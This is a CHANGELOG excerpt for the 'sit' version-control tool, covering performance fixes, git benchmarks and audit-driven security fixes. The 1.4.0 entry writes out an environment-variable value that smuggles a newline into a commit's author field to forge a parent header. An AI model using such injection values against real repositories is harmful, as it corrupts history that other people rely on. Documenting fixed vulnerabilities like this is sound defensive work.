  banner reports `"push":true`) and v0.8.8 added `--tls`; and `remote` claimed
  "local-path transport" when it has handled `file://` / `http://` / `https://` /
  `ssh://` since v0.8.x. `docs/guides/getting-started.md` was correct on all
  three — the CLI help was the only place that had drifted.

### Fixed

- **Deferral-comment sweep: 11 untracked deferrals in `src/` → 0.** `cyrius lint`
  flags a deferral comment that does not cross-reference a CHANGELOG / roadmap
  entry. Each was read and dispositioned rather than blanket-suppressed — two
  were **stale claims about shipped work**, two were **dead version tags**, two
  were not deferrals at all, and the rest are real and now tracked:

  | site | finding |
  |---|---|
  | `wire_http.cyr` | claimed https push was "a later bite" and `check_writable` gated https off — **v0.8.9 shipped https push and lit up that exact gate** |
  | `serve.cyr` | "mTLS is deferred to the **1.5.0** transport-trust minor" — that minor is **1.7.0** since the themed line shifted +1 at 1.4.0 |
  | `validate.cyr` | HFS-ignorable Unicode codepoints flagged as a "**v0.7** follow-up", unmoved from v0.7 to v1.4.6 — re-filed on the roadmap |
  | `object_db.cyr` | the patra BATCH-mode investigation is a *recorded decision*, not a deferral — `#skip-lint` |
  | `wire_http.cyr` | "batch_probed (0 = **not yet**, 1 = …)" describes a field's value, not a deferral — `#skip-lint` |
  | `refs.cyr`, `object_db.cyr` | `@{N}` on git repos, git short-prefix disambiguation — both cross-referenced to `.git/` CLI parity |
  | `wire.cyr`, `wire_http.cyr` | batched `WHERE hash IN (…)` pre-filter, HTTP base-path routing — newly tracked on the roadmap |
  | `serve.cyr` | the hand-bumped capabilities banner — tracked on the roadmap (see correction below) |

- ⚠ **Correction, same release.** The capabilities-banner deferral was first
  written up here as a *cyrius upstream ask* ("expose a source-level VERSION
  constant"). That was wrong twice over, and is recorded rather than quietly
  rewritten. It was **already tracked** — as a known footgun in the **v0.8.2**
  CHANGELOG (2026-05-13), which correctly called it a future sit cleanup — and
  it is **not blocked on cyrius**: `cyrius build` has no value-injection flag,
  but sit can generate `src/version.cyr` from `VERSION` and gate it in CI the
  way `dist/` sync already is. Filing it upstream would have parked a solvable
  sit task behind another repo. It now sits on sit's own patch line. The real
  lesson is the one the v0.8.2 entry illustrates: a "known footgun" recorded
  only in a CHANGELOG is not tracked, because CHANGELOG is the shipped record
  and the roadmap is the backlog.
- **A dangling roadmap cross-reference in `wire_https.cyr`.** It pointed at a
  roadmap section named `"Longer horizon"` that no longer exists; the content is
  now the 1.7.0 TLS-trust entry. It passed `cyrius lint` the whole time —
  **the deferral check is presence-based, not resolution-based**, so a
  cross-reference can satisfy it while resolving to nothing. Every roadmap
  reference in `src/` was checked to resolve; this was the only broken one.

### Known limitation

- **The three buffer-parser targets pin faults and hangs, not memory errors.**
  Proven, not assumed: with the new targets in place, `parse_tree`'s
  `alloc_or_die(name_len + 1)` was changed to `alloc_or_die(8)` — a straight
  heap overflow on every entry with a name over 8 bytes, hit ~200,000 times per
  run — and the suite **still reported `no crashes` and exited 0**. The
  allocator has enough slack that the overflow never leaves mapped memory.

  `_wildmatch`'s target *does* have teeth, because its failure mode is
  non-termination rather than corruption: raising `_GLOB_STEP_MAX` from 200,000
  to effectively unbounded makes the suite **hang** (killed at 200 s) where it
  otherwise completes in ~57 s. The probe is a 10-star pattern
  (`a*a*…a*b`) against 96 `a` — measured at 200,010 steps, i.e. budget-exhausted,
  where 4 stars over 32 chars finishes naturally in 41,448.

  This is the strongest case yet for the **cyrius ASAN / poisoned-allocator ask**
  already on the roadmap, and it is recorded there with the repro.

## [1.4.6] — 2026-08-19 — `status` stops being superlinear: two quadratics, both in the index path

1.4.4 caught `status` growing **24× for 10× the files** where git grows 1.6×.
1.4.5 fixed `index_find`'s linear scan and bought 20% — real, but it was not the
dominant term, and the roadmap entry for this release said to **profile rather
than guess**. Profiling found two more quadratics stacked on each other, neither
of them where the previous two guesses pointed.

| | 1.4.4 | 1.4.5 | **1.4.6** |
|---|---:|---:|---:|
| `status-100files` | 1.78× git | 1.59× | **1.37×** |
| `status-1000files` | 26.64× git (137.74 ms) | 21.35× (110.15 ms) | **4.98× (22.46 ms)** |
| sit growth, 100 → 1000 files | 24× | 21× | **5.2×** |

**−80% at N=1000 against 1.4.5.** sit now grows *sub*-linearly across that step
(5.2× the time for 10× the files); git grows 1.43×. Every phase of `cmd_status`
measured at both sizes is linear or better.

### Fixed

- **`sit add` no longer rewrites the entire staging index per file.**
  `index_upsert` read the whole index, filtered one path out in memory, and
  handed the survivors to `rewrite_index` — `DELETE FROM entries` plus a re-INSERT
  of **every** row, once **per staged file**. Staging N files wrote O(N²) rows.

  patra never returns emptied pages to a freelist (filed upstream, see below), so
  that write volume was permanent on disk rather than transient: a 1,000-file
  fixture reached a **277 MB `.sit/index.patra` holding 1,000 live entries**, and
  `sit status` full-scans that file on every invocation. The measured size curve
  matched `0.27 KB × (total inserts ever)` at both sizes — 2.67 MB at N=100,
  277 MB at N=1000 — which is what identified the mechanism.

  Now a targeted `DELETE FROM entries WHERE path = '<escaped>'` plus one INSERT:
  **O(1) rows written per staged file**. The same 1,000-file index is now
  **672 KB — 422× smaller** — and grows with live entries rather than with total
  stagings ever performed. The path is escaped via `patra_quote_str` (it is a
  working-tree filename, i.e. external data); a new `entries(path)` index keeps
  the delete a keyed lookup, built once behind a `.sit/index.indexed` marker
  exactly like `objects.hash` in 1.4.1.

- **`parse_index` no longer asks patra to sort, and `sort_entries` is no longer
  an insertion sort.** With the disk bloat gone, a second quadratic was exposed
  underneath it: `ORDER BY path`.

  | | plain scan | `ORDER BY path` |
  |---|---:|---:|
  | 1,000-row index, in situ | 3,753 µs | **42,150 µs** |
  | growth per 10× rows | 9.0× | **38×** |

  This was load-bearing by design and had been since **v0.6.11**: P-20 added the
  `ORDER BY` *specifically* so sit's O(N²) insertion sort would receive a
  pre-sorted vec and fall through in O(N). That did not remove the quadratic, it
  moved it into patra — whose `_sort_result_multi` is itself an insertion sort
  that `memcpy`s a full result row per shift, i.e. O(N² × rowsize) bytes moved.

  `sort_entries` is now a stable bottom-up **merge sort, O(N log N)** regardless
  of arrival order, and `parse_index` drops the `ORDER BY` and sorts the vec
  itself before returning — so the sorted-by-path contract every caller has
  relied on since v0.6.11 is unchanged. `parse_index` at N=1000 went
  **87,323 µs (1.4.5) → 5,366 µs**, growing 9.0× per 10× rows.

  ⚠ The insertion sort is now genuinely on the hot path (rows arrive unsorted),
  where before it was structurally guaranteed its best case. Its replacement is
  covered by a differential test against the old algorithm — empty, single,
  sorted, reverse, duplicates, odd length, prefix relationships
  (`a` / `a.txt` / `a/b`), and 200 scrambled entries to exercise all 8 merge
  passes.

### Changed

- **Toolchain pin `6.5.28` → `6.5.29`.** Resolves the profile-scoped `distlib`
  sidecar gap tracked on the roadmap: `cyrius distlib read` now writes
  `dist/sit-read.deps` (37 leaves) alongside `dist/sit.deps` (59), correctly
  dropping the network stack — `net`, `tls`, `tls_native`, `ws`, `http`,
  `sandhi` — that the lean read-only bundle exists to avoid. A `dist/sit-read.cyr`
  consumer following the sidecar no longer pulls in transports it cannot reach.

### Tests

- `tests/sit.tcyr` — `sort_entries` differential vs the pre-1.4.6 insertion sort
  (8 cases). **306 assertions**, up from 282.
- `tests/integration/run.sh` — S-28 regressions: index file stays compact after
  60 stagings, re-staging a path three times leaves one entry, a single quote in
  a filename round-trips through the targeted DELETE, and entries come back
  path-sorted without patra's `ORDER BY`. **94 checks**, up from 88.

### Upstream

- **patra — `ORDER BY` is an insertion sort, and `DELETE` never reclaims pages.**
  Filed as `docs/development/requests/2026-08-19-sit-order-by-insertion-sort.md`
  with both curves. `ORDER BY` costs **3.9× per doubling** where the unordered
  scan costs 1.96× (831 ms vs 7.4 ms at 2,000 rows); suggested fix is to sort an
  index permutation with a merge sort rather than shifting whole rows. Separately,
  a table's file grows with total rows ever inserted — measured at ~0.57 KB per
  insert across three delete patterns, reclaiming nothing — for which the ask is a
  page freelist. sit is not blocked on either: it now sorts in-process and no
  longer churns the index.

## [1.4.5] — 2026-08-18 — `index_find` gets the hashmap `tree_find` got in v0.6.6

The 1.4.4 large-tier fixture found `status` at **1.78× git on 100 files and
26.64× on 1000** — sit growing 24× for 10× the work where git grows 1.6×. Cause:
`index_find` was an **O(N) linear scan** called from O(N) loops, i.e. O(N²).

The identical defect was fixed for `tree_find` in **v0.6.6** (P-10/P-18) by
backing it with a memoized hashmap. `index_find` was missed and had been linear
ever since.

### Fixed

- **`index_find` (`src/index.cyr`) is now hashmap-backed** (P-10b), mirroring
  `_tree_find_map` exactly: a path → entry map built on first lookup per entries
  vec, cached by vec pointer for the process lifetime. `cmd_status` calls it once
  per working file *and* once per HEAD tree entry; `cmd_diff` and `cmd_rm` do the
  same.

  | | 1.4.4 | 1.4.5 |
  |---|---:|---:|
  | `status-100files` | 1.78× git | **1.59×** |
  | `status-1000files` | 26.64× git (137.74 ms) | **21.35× (110.15 ms, −20%)** |

  Worst case (a single lookup on a vec) is one map build + one lookup = O(N) +
  O(1) — the same complexity as the scan it replaces, so no caller regresses. No
  other benchmark row moved.

  **Safety of the pointer-keyed cache** is argued at the call site rather than
  assumed: an index entries vec is built entirely inside `parse_index` (its only
  `vec_push`) and never mutated afterwards; `sort_entries` reorders in place,
  which does not change the path → entry mapping; `dedupe_entries` returns a
  *new* vec, so it gets its own map; and entry payloads come from `alloc()`
  (bump, never freed), so an address is never recycled into a different vec
  within one process.

### Still open — `status` remains superlinear

⚠ **This did not make `status` linear, and the release notes should not imply it
did.** 10× the files still costs ~19× the time. Removing the O(N²) bought 20% at
N=1000, which means `index_find` was *not* the dominant term at this size — though
it would become dominant as N grows, so the fix matters more than the 20% suggests.

Something else in `cmd_status` is superlinear and **the cause is not yet
identified**. Tracked on the roadmap; it gets the same treatment `1.4.2` gave the
lookup curve — profile the phases, do not guess.

## [1.4.4] — 2026-08-18 — the benchmark fixture is a knob, and it immediately found two O(N²) paths

Every number in the head-to-head came from a **100-commit / 100-file** repo. That
fixture is small enough to hide quadratic behaviour — sit shipped 1.0 through
1.4.0 with `objects.hash` carrying no index at all, every object lookup a full
table scan, and **no benchmark ever showed it**. It surfaced only when someone
hand-built a 1,600-commit repo while chasing something else.

**No sit source change.** This is the harness plus what it found on its first run.

### Added

- **`FIXTURE_COMMITS` in `scripts/benchmark.sh`** (default `100`, so the standard
  run stays fast and comparable to every historical table):

  ```sh
  FIXTURE_COMMITS=1000 ./scripts/benchmark.sh   # ~10x, minutes
  FIXTURE_COMMITS=5000 ./scripts/benchmark.sh   # the "would have caught it" tier
  ```

  Row labels carry the size (`log-1000commits`, `status-1000files`, …) so a
  large-tier table can never be mistaken for a default-tier one when pasted into
  the docs. Default-tier values are unchanged.

### Found — two superlinear paths the default tier rates as benign

At 10× the repository (100 → 1000 commits/files):

| operation | ratio @100 | ratio @1000 | sit growth | git growth |
|---|---:|---:|---:|---:|
| `log` | 2.54× | 6.59× | 8.0× | 3.1× |
| `status` | **1.78×** | **26.64×** | **24×** | 1.6× |
| `clone` | **5.17×** | **60.80×** | **34×** | 2.9× |

`status` and `clone` grow ~24× and ~34× for 10× the work while git grows 1.6× and
2.9×. The default fixture rates them 1.78× and 5.17× — entirely benign-looking.

- **`status` is O(N²), and the cause is identified.** `index_find`
  (`src/index.cyr:515`) is a **linear scan** over the index, and `cmd_status`
  calls it once per working file *and* once per HEAD tree entry. The identical
  problem was fixed for `tree_find` in **v0.6.6** (P-10/P-18) by backing it with a
  hashmap — `index_find` was missed and has been linear ever since. Tracked as the
  next patch item; it is a one-function change but earns its own before/after
  measurement rather than riding along here.
- **`clone` growth is not yet diagnosed** — plausibly the same index path via
  materialize, plus per-object round trips. Tracked.

Both are recorded rather than fixed, because the fixture is this release's
deliverable and each fix deserves its own measured change.

## [1.4.3] — 2026-08-18 — the patra fix lands: `log` −64%, `clone` −43%, and the lookup curve is flat

Toolchain `6.5.26` → `6.5.28`, which folds **patra 1.13.8** — including the
result-buffer sizing fix sit filed and profiled. This is the payoff release for
that whole investigation: **sit does no work here, it just picks up the win.**

### Changed

- **Toolchain pin `6.5.26` → `6.5.28`.** Folded dependency versions:
  sakshi `2.4.10`, sankoch `2.7.8`, sigil `3.12.9`, **patra `1.13.8`**.
  No sit source change was required.

### Performance

- **The object-lookup curve is now FLAT.** 1.4.1 added the missing index on
  `objects.hash`, which helped but left a residual O(table) cost; profiling
  traced that to patra allocating and zeroing a result buffer sized for the whole
  table on every query. Fixed upstream in patra 1.13.1 and folded here.

  Same fixture, same command, only the store growing:

  | objects in store | 1.4.1 | 1.4.3 |
  |---|---:|---:|
  | ~300 | 13 ms | **5 ms** |
  | ~1200 | 35 ms | **5 ms** |
  | ~3100 (30 MB store) | ~125 ms | **5 ms** |

  Flat across a 10× store growth, where it was previously quadratic.

- **Head-to-head vs git**, same harness as 1.4.2:

  | operation | 1.4.2 | 1.4.3 | ratio to git |
  |---|---:|---:|---:|
  | `log-100commits` | 24.71 ms | **8.98 ms** (−64%) | 6.33× → **2.18×** |
  | `clone-100commits` | 122.65 ms | **69.39 ms** (−43%) | 8.64× → **4.98×** |
  | `status-100files` | 5.91 ms | 5.62 ms | 1.83× → 1.76× |

  Everything else is within noise. **`clone` is no longer the worst row** —
  `add-1MB` (6.25×, sankoch `zlib_compress`) now is.

### Rejected — `entries.path` index

The roadmap slotted "index `entries.path` in `index.patra`" as 1.4.3, with the
caveat that the win was unproven and to verify point lookups existed first.
**Verified: they do not.** The staging index has exactly three operations —
`CREATE TABLE`, `DELETE FROM entries` (no WHERE), and
`SELECT path, hash_hex FROM entries ORDER BY path` (a deliberate full scan that
wants every row, ordered). There is no `WHERE path = …` anywhere.

`rewrite_index` is delete-all + insert-all, so an index would add a B-tree write
per row on **every** `sit add` / `rm` / `reset` and accelerate nothing. That is a
pure regression, so it is **not implemented** and is struck from the roadmap.
Recorded here because "we considered it and measured why not" is the useful
artifact, not a silently dropped item.

## [1.4.2] — 2026-08-18 — the residual lookup curve is patra's fixed page cache

**No sit code change.** This release is the 1.4.2 investigation itself: profiling
the object-lookup curve 1.4.1 left behind, and filing it where it can be fixed.
The version exists so the finding has a citable home; the binary is 1.4.1's.

### Found

- **The residual per-lookup growth is patra's fixed 1024-slot page cache, not
  sit.** `PcConst { PC_CAP = 1024 }` caps resident pages at roughly **4 MB
  regardless of database size**. Past that, every B-tree descent re-reads interior
  pages from disk.

  Measured in pure patra — same key, same index, only file size varying:

  | DB file size | ns / indexed query | |
  |---|---:|---:|
  | ~1.2 MB (fits cache) | 131,993 | 1.0× |
  | ~4.8 MB (just past) | 346,313 | 2.6× |
  | ~32.8 MB (8× cache) | 1,989,206 | **15.1×** |

  **Row count is not the driver.** A separate probe grew rows 500 → 5,000 at small
  file size and lookups stayed flat (40.8 → 42.5 → 42.8 µs). The index works
  correctly; the pages simply are not resident.

  Confirmed from sit's side by phase-resolving `read_object` over 50 reads:

  ```
                     300-object repo      4800-object repo
  patra_query          10,219 us            123,419 us   <-- all of the growth
  result_read_bytes        96 us                 96 us
  zlib inflate          2,150 us              2,126 us
  ```

  Filed as [`patra/docs/development/requests/2026-08-18-sit-page-cache-fixed-1024-slots.md`](https://github.com/MacCracken/patra)
  — sit has no further lever here: the index exists (added 1.4.1), the query is a
  single equality on the indexed column, and the per-call work is already minimal.

- **sit reaches that cliff far sooner than it should, and that part *is* sit's.**
  For an identical 1,600-commit history:

  | store | size |
  |---|---:|
  | sit `objects.patra` | **62.8 MB** |
  | git loose (unpacked) | 6.4 MB |
  | git packed | **1.1 MB** |

  sit's store is **57× git's packed size** and 10× git's *loose* size, because sit
  has no delta compression or packing and every object occupies at least one page.
  A 60 MB store against a 4 MB cache is a ~16× overshoot, which is why a
  1,600-commit repository already sits deep in the degraded regime.

### Changed — planning

- **"Pack bundles + `gc` / repack" moves from *heavier / unscheduled* to the top
  structural item on the roadmap.** It was filed as a disk-space and
  transfer-efficiency feature. It is actually the lever that keeps sit's working
  set inside patra's cache — i.e. it is upstream of the read-performance curve,
  not adjacent to it. That reframing is the main planning output of this release.

## [1.4.1] — 2026-08-18 — every object lookup was a full table scan

Wires the two dependency capabilities that had been sitting available-but-unused.
Wiring the first one turned up something considerably worse than the missing
call: **`objects.hash` had no index, so every object lookup was a full table
scan** and `log` / `status` / `diff` / `clone` were quadratic in repository size.

**`clone-100commits` 167.32 → 122.65 ms (−27%)**, ratio to git **12.13× → 8.64×**
— it was the worst row in the head-to-head and is now not. `log-100commits`
−13%. The 100-commit fixture *understates* both, because the effect it removes
grows with repo size.

### Fixed

- **`objects.hash` was unindexed, so patra fell back to a full table scan on
  every `read_object` / `db_object_has` / `resolve_hash`.** patra's
  `_patra_query_exec` takes an indexed-WHERE path only when the column has a
  B-tree; sit created the table with a bare `CREATE TABLE` and never an index.

  Measured with an identical 50 commit reads, varying only the table size:

  | objects in table | `log -n 50`, before | after |
  |---|---|---|
  | ~300 | 14, 15, 15 ms | 13, 13, 13 ms |
  | ~1200 | 44, 43, 45 ms | 35, 35, 35 ms |

  4× the table for 3× the time on the *same work* is the signature of a scan. A
  single `cat-file` on the 1200-object repo went 3703 → 2329 µs (−37%).

  ⚠ **The residual scaling is not gone.** 13 → 35 ms across a 4× table is still
  not flat, so something on patra's indexed path continues to grow with table
  size. That is an upstream question and is on the roadmap; this release removes
  the sit-side cause (no index at all), not the whole curve. Said plainly rather
  than claiming the quadratic behaviour is fixed.

  Both the local store (`object_db.cyr`) and the **remote** store
  (`wire.cyr`, the handle `clone` reads every object through) are indexed.
  `CREATE INDEX` rebuilds over all existing rows, so it must run once, not per
  open: `.sit/objects.indexed` is the marker, written only after a successful
  build so an interrupted migration retries. Fresh repos build an empty tree for
  free; pre-1.4.1 repos pay one rebuild on first open.

### Changed

- **`db_object_insert_raw` now uses `patra_insert_row_or_ignore` (P-11)** — one
  B+ tree op per object instead of two. The old path ran a full `db_object_has`
  SELECT and only then inserted; or-ignore folds the conflict probe into the
  write and checks the indexed key *before* allocating the BYTES content chain,
  so a duplicate costs only the probe. Caller contract is unchanged (1 = already
  existed, 0 = written), so `copy_objects` still counts real inserts.

  ⚠ **This is correct only because of the index above.** patra's or-ignore needs
  `SCH_IDX_ROOT`; with no index it silently falls through and *always inserts*.
  Wiring it alone — the roadmap item as originally written — would have turned a
  dedup into a duplicate-row generator. The two changes must not be separated.
- **All 15 `zlib_decompress` sites now use `zlib_decompress_with_ratio_cap`**
  (P-12) at a 1000:1 bound, checked incrementally during inflate.

  ⚠ **Narrow backstop, not a headline defence, and the source says so.** zlib's
  theoretical maximum is ~1032:1, so this rejects almost nothing a real encoder
  emits and the 16 MiB absolute ceiling remains load-bearing. What it closes is
  the shape the absolute cap handles worst — a tiny input engineered to expand to
  the full ceiling (16 KiB → 16 MiB is ratio 1024, now refused mid-inflate).
  Deliberately not tighter: 1 MiB of identical bytes compresses near 1000:1, so a
  tighter cap would reject legitimate objects. Wrong trade for a VCS.

## [1.4.0] — 2026-08-18 — `fsck` reports missing objects; commit identities can't forge headers

Two integrity fixes that belong together: one manufactures a corrupt repository,
the other is why sit couldn't see it.

**Why this is a minor and not a patch**: `fsck` gains a new output line
(`missing <oid>`) and, more importantly, **now exits non-zero on a repository it
previously called clean**. That is an observable behaviour change — a CI job
running `sit fsck` on an already-broken repo will start failing, correctly.
Nothing else changes; there is no new command, flag, or API symbol.

> The `1.4.0` slot was previously pencilled in for annotated & signed tags. That
> themed line shifts down one (tags → `1.5.0`, history tools → `1.6.0`, TLS trust
> → `1.7.0`, wider merge → `1.8.0`); see [the roadmap](docs/development/roadmap.md).

### Fixed

- **`fsck` did not report a MISSING object.** It enumerated only objects that are
  **in** the store, flagging unreadable ones as `unreadable <hex>`. An object
  that is simply **absent** — a commit whose `parent` or `tree` names an oid the
  store does not contain — was never enumerated at all, and
  `fsck_walk_reachable` silently skipped what it could not read. The canonical
  broken-repo shape therefore reported **`0 bad, 0 dangling`** and exited 0.

  The walk now records referents it cannot resolve and `cmd_fsck` splits them:
  present in the store → already reported `unreadable` by the integrity pass
  (not double-counted); absent → reported as **`missing <oid>`** and counted
  toward `bad`, which also makes the existing `--prune` tripwire cover it (
  pruning a repo that is already missing objects would compound the damage).

  ⚠ **Shallow clones are exempt, and the test suite is what said so.** A
  `clone --depth N` boundary commit's parents are absent *by design*; the first
  cut of this change reported them as missing and the existing `--depth 1`
  scenario failed immediately. `.sit/shallow` is now consulted during the walk,
  matching how git treats `.git/shallow`.
- **A newline in a commit identity forged a header line in the object.**
  `write_sanitized` guards every *display* path (S-21), but the commit and merge
  builders memcpy the author/committer name and email straight into the object
  body, where the ident line is `author <NAME> <<EMAIL>> <ts> +0000\n`. Verified:
  `SIT_AUTHOR_NAME=$'evil\nparent <64-hex>'` produced a commit object carrying a
  **fabricated `parent`** — two of them, author and committer — which every
  downstream parent walk then believes. And because that forged parent doesn't
  exist, `fsck` called the repo clean; the two fixes in this release are the same
  bug seen from both ends.

  New `ident_sanitized()` drops control bytes (including NL/CR) plus the `<` and
  `>` that delimit the email, before framing — mirroring git's ident "crud"
  removal — with a re-fallback if sanitizing empties the field.

  ⚠ **Scope is narrower than it looks and the fix is not urgent**: the
  `.sit/config` route was already closed, because the config parser is
  line-based and `user.name` can never carry a newline. The live vector is the
  `SIT_AUTHOR_NAME` / `SIT_AUTHOR_EMAIL` environment variables — self-inflicted.
  Fixed anyway, because a forged parent is repository corruption regardless of
  who caused it, and "the parser happens to stop it" is not a guarantee.

### Changed

- **`load_shallow_set()` extracted** to `object_db.cyr` (earlier in the include
  chain, so the single-pass dist bundle stays forward-only). `cmd_log` had an
  inline copy of the same loader; it now shares this one.
- **`_wildmatch`'s step budget moved from function entry into the `*` branches.**
  Only the star paths can blow up (they fan out into "match empty" / "consume one
  byte"); every other path consumes a pattern byte *and* a string byte per call,
  so that recursion is already bounded by `min(plen, slen)`. Same bound, less
  work on the `is_ignored` hot path.

  ⚠ **This is not a regression fix, and the benchmark note says so.** The
  `is_ignored-*` numbers read ~10% slower than the v1.3.7 snapshot, which looked
  like the budget's fault. It isn't: building v1.3.7's `index.cyr` — which has
  **no budget at all** — against the current toolchain benches *slower*
  (36.55 µs) than the shipped v1.4.0 (35.61 µs). The gap is 6.5.24 → 6.5.26
  codegen; the budget costs nothing measurable either way. See
  [`docs/benchmarks/2026-08-18-v1.4.0.md`](docs/benchmarks/2026-08-18-v1.4.0.md).
- **Toolchain pin `6.5.24` → `6.5.26`** (latest published; clears the
  manifest-vs-wrapper drift warning). Source needed no change to build or pass,
  and the tree is already clean under the 6.5.26 formatter. Since 1.3.6 this pin
  is the **single lever for every dependency**, so it also confirms the folded
  set: sakshi `2.4.10`, sankoch `2.7.7`, sigil `3.12.9`, patra `1.13.0` — all
  four resolve byte-identical to the snapshot.

  ⚠ **sankoch `2.7.8` is deliberately NOT here.** It was cut in this same
  session but is not yet folded into a cyrius release, and the pin can only
  select what the snapshot ships. Nothing in 2.7.8 affects sit — it is a
  toolchain catch-up with zero source change, ten byte-identical bundles — so
  there is nothing to wait for; sit picks it up on the next fold.

### Benchmarks

- **Head-to-head vs git refreshed** for the first time since v0.6.12 (April) —
  [`docs/development/benchmarks-git-v-sit.md`](docs/development/benchmarks-git-v-sit.md).
  **sit is faster on 9 of 10 operations in absolute terms than it was at v0.6.12**,
  despite the ~1,150 lines of bounds checks the v1.3.6–v1.4.0 audit arc added:
  `add-1KB` −20%, `commit` −17%, `init` −14%, `add-64KB` −13%, `add-1MB` −11%,
  `diff` −10%, `status` −7%, `fetch` −5%, `clone` −4%; `log` flat. Against git it
  wins `fetch` (0.25×), `commit` (0.58×), `init` (0.65×), ties `add-1KB`, and loses
  the six read/compress-heavy rows.

  ⚠ **The `log` and `clone` ratios widened, and that is git getting faster, not sit
  getting slower** — git's `log` improved 9% and its `clone` 9% across 2.53.0 →
  2.55.0. Verified rather than assumed, because those two ops do the most
  per-object reads and v1.3.8 added a `hex_prefix_valid` gate to `read_object`:
  building v1.3.7's sources against the *same* toolchain and timing `log` on the
  same fixture gives 28–30 ms against v1.4.0's 28–29 ms. **Indistinguishable.**
- **Two slow rows are now sit-side wiring rather than upstream work** — a change
  since v0.6.12, when every gap waited on a dependency release.
  `patra_insert_row_or_ignore` and `zlib_decompress_with_ratio_cap` both ship in the
  current folded versions and sit does not call them yet; `clone` (12.13×, the worst
  row) is the operation that would move.

### Added

- **`tests/integration/run.sh` scenario 13** — five assertions. The three that
  pin the new behaviour all fail against a pre-fix binary: the forged-parent
  check finds **2** injected lines, `fsck` prints no `missing`, and it exits
  **0**. The shallow-exemption assertion passes on both, as a don't-regress guard.

## [1.3.9] — 2026-08-18 — the deferred findings, closed

Clears the entire deferred queue from the 2026-08-18 deep audit. 1.3.8 shipped
every CRITICAL and HIGH and named ten MEDIUM/LOW findings it deliberately left;
this release fixes all of them, plus the three sub-items they expanded into.
**The audit backlog is now empty.**

The headline is a plain functional bug, not a security one: **sit refused to
diff any file over 8192 lines that was added or deleted.**

### Fixed — correctness

- **MEDIUM — sit would not diff a file of more than 8192 added/deleted lines.**
  `lcs_diff`'s S-07 overflow guard capped **each dimension** at 8192 before
  computing the cell count. For a pure addition `n1 == 0`, so the DP table is
  `1 x (n+1)` — 8194 cells, ~64 KB, trivially in budget — but the per-dimension
  cap still forced the Myers fallback, whose edit-distance cap (4096) cannot
  represent an 8193-line insertion. Myers refused, and sit printed a header,
  `diff table exceeds cap; file too large`, and **zero content lines**.

  Verified at the exact boundary: 8192 lines diffed fine, 8193 produced nothing.
  It hit `sit show`, `sit diff`, `sit diff --staged` and `sit_diff_path` — so
  owl and thoth too — for any large file added or removed. Replaced with an
  overflow-safe test of the **real product** by division, so the multiply only
  runs once it is proven to fit. 8193- and 20000-line additions now diff in full.
- **LOW — `-U0` did not produce a zero-context patch.** The hunk-close path
  pushed into `pending` without the ctx trim the open path applies, so at
  `ctx == 0` `pending` never drained and every hunk after the first inherited a
  leading context line. sit emitted `@@ -30,2 +30,2 @@` where GNU `diff -U0`
  emits `@@ -31 +31 @@`. Output now matches GNU diff exactly.
- **LOW — `-U<N>` was unbounded and could hang.** At `ctx >= 2^62` the `2 * ctx`
  comparison overflowed negative, sending the first context line into the
  hunk-close branch where `while (k < ctx) vec_pop(hunk)` spun ~4.6e18 times.
  `ctx` is now clamped at the `group_hunks` choke point, covering both callers.
- **LOW — a failed auto-merge write was silently ignored on the conflict path.**
  Files that merged cleanly are written alongside the conflict-marker ones, and
  a dropped write left such a file at its **old** content while the user was
  told only that *other* paths conflicted — so they resolve those, commit, and
  lose the merge with no error ever shown. Now reports to stderr, matching the
  S-16 checking the clean-merge path already does.

### Security

- **MEDIUM — `fsck --prune-now` could delete objects a live tree still
  references.** `parse_tree` silently discards entries with a non-allowlisted
  mode (e.g. `100755`) or an unsafe name (e.g. `.git`), so `fsck_walk_reachable`
  never enqueues what they point at; the object is reported `dangling` and
  pruned. Neither existing tripwire fired — `bad` stays 0 because both objects
  read fine, and the all-unreachable check does not apply. Reachable remotely:
  `_serve_rehash_and_insert` validates framing, type and SHA-256 but never
  parses a tree body, so such a tree can simply be pushed. `parse_tree` now
  counts its drops and `fsck` refuses to prune when a reachable tree has
  unparseable entries — a malformed tree is structural corruption, not garbage.
- **MEDIUM — unvalidated object ids reached the *remote-handle* SQL path.**
  1.3.8 gated `read_object` (the local store), but the wire layer talks to a
  separate patra handle: `db_object_read_raw` interpolated an id lifted from a
  remote's commit body into a SQL literal with no gate, and its unconditional
  64-byte copy made a short string an out-of-bounds read. Now gated.
  **LOW —** `ssh_remote_read_raw` had drifted from its HTTP sibling and omitted
  the same check; realigned.
- **MEDIUM — a remote could drive unbounded client allocation.** The
  clone/fetch/push reachability walk had no object cap, and nothing is freed
  mid-walk, so a server advertising a synthetic history allocated until the
  machine gave out (the `--depth` cap only applies when passed). Bounded by
  `SIT_MAX_WIRE_OBJECTS` (10M — above the whole Linux kernel repo). The four
  call sites now **propagate** the failure: a walk that hits the cap must abort
  the operation, because copying a partial object set and then moving the ref
  would leave a repo whose tip has missing ancestors — worse than the DoS.
- **MEDIUM — `sit_repo_open` probed the wrong directory.** It ran
  `_detect_repo_backend()` **before** `sit_set_repo_root(cwd)`, but the probe
  goes through `sf_exists` → `sit_abs`, which needs the root. A consumer passing
  a real path (rather than `"."`) detected the backend of whatever directory the
  process happened to be in, then read from `cwd`. Invisible on Linux today
  because every in-tree consumer passes `"."`, and precisely the case AGNOS
  needs. Order swapped; the root is cleared again if the open fails.
  **MEDIUM —** `git_pack`'s pack-directory probe used a raw cwd-relative
  `is_dir()` that bypassed the same seam; routed through `sit_abs_str`.
- **LOW — config values were echoed to the terminal unsanitized.** Writes go
  through `config_value_valid`, but a config file can arrive from outside the
  process, so a value read back is not necessarily one sit wrote. Now routed
  through `write_sanitized`, the S-21 defence already applied to commit authors.
- **LOW — `read_merge_head` returned 64 unvalidated bytes** that are memcpy'd
  into a commit's `parent` header. Now hex-gated like every other ref consumer.

### Closed by the 1.3.8 fixes (verified, no new code)

- `sit_repo_branch` returning raw control/ANSI bytes to owl and thoth. It flows
  through `current_branch_name` → `read_head_ref_path`, which 1.3.8 gated with
  `refname_valid`; `_ref_is_bad_char` already rejects every byte `< 32` and 127.
  Confirmed against an ANSI-poisoned `.git/HEAD`: rejected, no escape bytes
  reach output. Recorded rather than re-fixed.

### Added

- **`tests/integration/run.sh` scenario 12** — five S-26 assertions. Three fail
  against a pre-fix binary with exactly the reported symptoms: the 8193-line
  diff yields **0** content lines, `-U0` emits `@@ -30,2 +30,2 @@`, and the huge
  `-U<N>` **times out**. ⚠ The two fsck assertions pass on both builds — they
  guard that a well-formed repo still prunes; provoking the refusal needs a
  crafted malformed tree, which is not shell-constructible, so that path is
  covered by code review rather than by this test.

## [1.3.8] — 2026-08-18 — deep audit: `sit merge` crashed on an ordinary merge, plus 14 more fixes

